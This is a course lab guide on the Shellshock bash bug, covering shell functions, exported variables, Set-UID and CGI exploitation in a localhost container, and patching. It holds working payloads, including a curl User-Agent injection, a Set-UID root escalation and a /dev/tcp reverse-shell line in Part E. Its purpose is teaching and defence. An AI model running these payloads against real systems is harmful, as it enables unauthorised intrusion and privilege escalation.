# Guided Lab: Shell Functions, Environment Variables & Shellshock (CVE-2014-6271)

**Computer and Network Security** · Companion guide for working through the lab yourself.

> **How to use this guide.** This is a *learning* walkthrough, not an answer key. For every step:
> **(1)** read what the command does and *why*, **(2) predict** the output before you run it,
> **(3)** run it exactly, **(4)** write down what you *actually* saw in your lab notebook.
> The checkpoint questions (❓) are the real deliverable — space is left for **your own words**.
> Pasted output with no explanation earns nothing; a clear account of a step you struggled with earns full credit.

---

## 0. Lab environment

Parts A–C run on **any** bash. Parts **D–E** need an *old, deliberately vulnerable* bash (pre-patch, 2014). Modern Ubuntu bash (5.x) is patched, so use the prebuilt Docker container for D–E:

```bash
docker pull vulnerables/cve-2014-6271
# Bind to localhost only so it is NEVER reachable off the machine:
docker run --rm -it -p 127.0.0.1:8080:80 vulnerables/cve-2014-6271
```
Vulnerable CGI endpoint: `http://localhost:8080/cgi-bin/vulnerable`. For a vulnerable interactive shell (Parts D, E1): `docker run --rm -it vulnerables/cve-2014-6271 /bin/bash`.

### Safety checklist (read before Part D)

- [ ] Everything stays **inside the host-only / internal lab network** (or a container bound to 127.0.0.1). Never aim a payload at a machine or service not assigned to this lab.
- [ ] **Snapshot the VM** (or use `--rm` containers) so you can roll back.
- [ ] Use **only the harmless markers** given here (`id`, `echo`, `touch /tmp/…`). Do not go beyond proving a command ran.
- [ ] At the end (Part F) restore a patched bash and the original `/bin/sh`. Don't leave an exploitable machine running.

> These rules *are* part of the lesson: a professional only ever runs an exploit against a target they are authorised to test.

### Check your starting point

```bash
bash --version
env x='() { :;}; echo VULNERABLE' bash -c 'echo test'
```
- Prints **`VULNERABLE`** → exploitable bash (what Parts D–E need).
- Prints only `test` → patched bash; use the Docker container for D–E.

**What you saw:**
```
(paste result here)
```

---

## Part A — Shell functions

A shell function is a named block of commands bash keeps **in memory** for the current shell.

```bash
foo() { echo "inside foo"; }   # 1. define it
foo                            # 2. call it            -> inside foo
declare -f foo                 # 3. print the function bash is holding
unset -f foo                   # 4. remove it
declare -f foo                 # 5. prints nothing — foo is gone
foo                            # 6. bash: foo: command not found
```

**Why:** bash stores the function body in its own memory as part of the shell's state. `declare -f` dumps that text back; `unset -f` deletes it. Shellshock is what happens when bash rebuilds a function from an *untrusted* source (Part C onward).

### ❓ A1
*What exactly does `declare -f foo` print, and where was that text stored? After `unset -f`, why does calling `foo` fail?*

> **Your answer:**
> _(Hint: `declare -f` reprints the function definition bash keeps in this shell process's memory; `unset -f` removes that entry so the name resolves to nothing — "command not found".)_

### ❓ A2
*Does a function defined in this shell exist in a brand-new child shell? Test it:*
```bash
foo() { echo "inside foo"; }
bash              # start a child shell
declare -f foo    # what does the child show?
exit
```
> **Your answer (predict first, then run):**
> _(You'll return to this in Part C — note whether the child sees `foo`, and why.)_

---

## Part B — Shell variables vs environment variables

The dividing line is **`export`**.

```bash
FOO=hello                           # a plain shell variable
echo $FOO                           # visible here        -> hello
bash -c 'echo child sees: $FOO'     # child sees nothing  -> child sees:
export FOO                          # now export it
bash -c 'echo child sees: $FOO'     # child now sees it   -> child sees: hello
```
```bash
LOGNAME2=test            # NOT exported
export LOGNAME3=test     # exported
env | grep LOGNAME       # env runs in a CHILD process — what crossed over?
```

**Why:** a plain shell variable lives only in the current shell. `export` marks it to be copied into the environment block every *child* process inherits. `env` is a child, so it only sees exported variables. This "crossing into the child" is the mechanism Shellshock rides on.

### ❓ B1
*Predict which of `LOGNAME`, `LOGNAME2`, `LOGNAME3` reach the child. Run it. Which appeared, which did not, and why?*
> **Your answer:**

### ❓ B2
*A shell variable becomes an environment variable at one specific moment — when? What do `fork()` and `execve()` each do to the environment a child receives? (One sentence each.)*
> **Your answer:**
> _(Think: `export` is the moment. `fork()` copies the parent's environment into the child; `execve()` replaces the program image but hands it that same environment block.)_

---

## Part C — Carrying a function to a child process

**Approach 1 — export the function itself:**
```bash
foo() { echo "hello from foo"; }
export -f foo            # note the -f  (export the FUNCTION)
bash -c 'foo'            # the child bash runs it -> hello from foo
```
**Approach 2 — an environment variable whose *value looks like* a function:**
```bash
foo='() { echo "hello from foo"; }'   # in THIS shell it is just a STRING
declare -f foo                        # nothing: foo is not a function here
export foo
bash -c 'foo'                         # the CHILD bash turns the string back into a function
```

**Why:** In Approach 2 the parent never defined a function — `foo` is just text. When the child bash starts, it scans its inherited environment, sees a value starting with `() {`, and **re-creates a function from it**. That "turn an environment string back into code" step is where the bug lives.

### ❓ C1
*Why does `declare -f foo` show nothing in the parent, yet the child can call `foo`? What did the child bash do to the environment variable?*
> **Your answer:**

### ❓ C2
*The space in `() {` matters. Change it to `(){` and rerun Approach 2. What happens, and what does that tell you about how bash recognises a function definition?*
> **Your answer:**

---

## Part D — Watch Shellshock fire

The bug (CVE-2014-6271): bash kept **parsing past the end of the function body**, so any command tacked on *after* the `}` got **executed** during the rebuild.

```bash
export foo='() { echo "the function"; }; echo "EXECUTED DURING PARSING"'
bash -c 'echo child started'
```
On a vulnerable bash you'll see **`EXECUTED DURING PARSING`** — a command you never called.

**What you saw:**
```
(paste it here)
```

### ❓ D1
*Which line printed the extra text — your `bash -c 'echo child started'`, or the parsing of `foo`? How do you know?*
> **Your answer:** _(Hint: the extra text appears as the child starts up, from parsing the environment, not from your command.)_

### ❓ D2
*What should bash have done with the text after `}`, and what did it do instead?*
> **Your answer:** _(It should have stopped at the end of the function definition; instead it kept reading and executed what followed — traced to `parse_and_execute()` reading more than a function definition.)_

### ❓ D3
*State the two conditions a program must meet to be exploitable this way. For each, give one example that meets it and one that does not.*
> **Your answer:** _(Two conditions: (1) attacker-controlled data reaches a process's **environment**, and (2) that process then **runs bash**. E.g. a CGI run by bash meets both; a GUI app that never spawns a shell fails #2.)_

---

## Part E — The two classic targets (lab / container only)

### E1 — Set-UID program

`vul.c` is Set-UID **root** and calls `system("/bin/ls -l")`. `system()` runs `/bin/sh` → bash. So attacker-controlled env → `system()` → bash → the bug → marker runs **as root**.

Inside a vulnerable container (`docker run --rm -it vulnerables/cve-2014-6271 /bin/bash`):
```bash
ln -sf /bin/bash /bin/sh          # default /bin/sh (dash) is NOT vulnerable
gcc -o vul vul.c
chown root vul
chmod 4755 vul                    # Set-UID root (the leading 4)
export foo='() { echo hi; }; id'  # 'id' is the harmless marker
./vul
```
**Expected:** `id` shows **`uid=0(root)`** — the marker ran with the program's privilege.

#### ❓ E1
*Whose user id does `id` report? Explain the full chain: exported `foo` → `vul` → `system()` → bash → the bug → your marker. Why did it run with the program's privilege?*
> **Your answer:** _(Chain: `./vul` is Set-UID root → does `setuid(geteuid())` → calls `system("/bin/ls -l")` → `/bin/sh`(bash) inherits your env → parses `foo`, hits the bug, runs `id` as root → `uid=0(root)`.)_

### E2 — CGI program

Apache passes client request headers to a CGI script as environment variables (`User-Agent` → `HTTP_USER_AGENT`). Using the Docker container (web server on `127.0.0.1:8080`):
```bash
# See client data arrive:
curl -A "hello-agent" http://localhost:8080/cgi-bin/vulnerable
# The exploit (harmless marker):
curl -A '() { :;}; echo; echo; /usr/bin/id' http://localhost:8080/cgi-bin/vulnerable
```
(Two-VM version: victim runs Apache with `test.cgi` in `/usr/lib/cgi-bin/`, attacker curls `http://<victim-ip>/cgi-bin/test.cgi`.)

**Expected:** `id` runs server-side and returns **`www-data`**.

#### ❓ E2
*Trace how your `-A` string became a server-side environment variable (name the Apache `fork()`/`exec()` step). The server runs as `www-data`, not root — what does that limit, and what damage is still possible?*
> **Your answer:** _(Apache `fork()`s a child, sets request headers into its environment, `exec`s the bash-run CGI; bash parses the value and hits the bug. `www-data` limits you to that user, but reading world-readable files, reaching internal services, pivoting, and reverse shells remain possible.)_

### E3 — Reverse shell (concept; lab VMs only)

File descriptors: **0 = stdin, 1 = stdout, 2 = stderr**.
```bash
# Attacker VM only — listen:
nc -lnvp 9090
# Victim side (delivered via the E2 payload, pointing at YOUR attacker VM):
#   /bin/bash -i > /dev/tcp/<attacker-ip>/9090 0<&1 2>&1
```

#### ❓ E3
*Explain each redirection. Why is a plain `/bin/bash -i` on the server useless to a remote attacker without this redirection?*
> **Your answer:** _(`> /dev/tcp/…` sends stdout to the socket; `0<&1` points stdin at the same socket; `2>&1` sends stderr there too. Without it, `/bin/bash -i` uses the victim's local terminal, which the remote attacker can't see or type into.)_

---

## Part F — Fix it, then prove it is fixed

```bash
apt-get update && apt-get install --only-upgrade bash   # 1. patch bash
env x='() { :;}; echo STILL_VULNERABLE' bash -c 'echo test'   # 2. re-run the self-test
```
On a patched bash the extra command no longer runs (no `STILL_VULNERABLE`).

### ❓ F1
*Re-run your Part E1 injection against `vul` after patching. What happens now?*
> **Your answer:** _(The trailing `id` no longer executes — patched bash defines the function and stops.)_

### ❓ F2
*Why does rewriting the program to call `execve()` directly remove this class of risk, even on an unpatched bash?*
> **Your answer:** _(`system()` always launches a shell that parses the environment; `execve("/bin/ls", …)` runs the target binary directly with no shell in between, so there's no bash to mis-parse a crafted environment variable.)_

### ❓ F3
*Why does the Service approach have a smaller attack surface than Set-UID, and why did Android drop Set-UID/Set-GID? Tie it to who controls the environment the privileged code runs in.*
> **Your answer:** _(With Set-UID the attacker launches the privileged code and controls its environment/args/fds; a Service is started by the system in a clean, controlled environment and takes only well-defined requests, so the attacker never controls the environment the privileged code runs in.)_

### Restore
```bash
ln -sf /bin/dash /bin/sh     # undo the /bin/sh change from E1
```

---

## What to hand in

Your **lab notebook**: for each part, the commands you ran, the output you saw, and your written answer to every ❓. Where a prediction was wrong, say so and explain why — that's where the learning shows.

---

### The whole bug in three lines
```bash
export foo='() { :;}; echo pwned'   # value looks like a function + a trailing command
bash -c 'true'                      # child bash parses foo from the environment...
# -> prints 'pwned'                 # ...and runs the trailing command it should have ignored
```
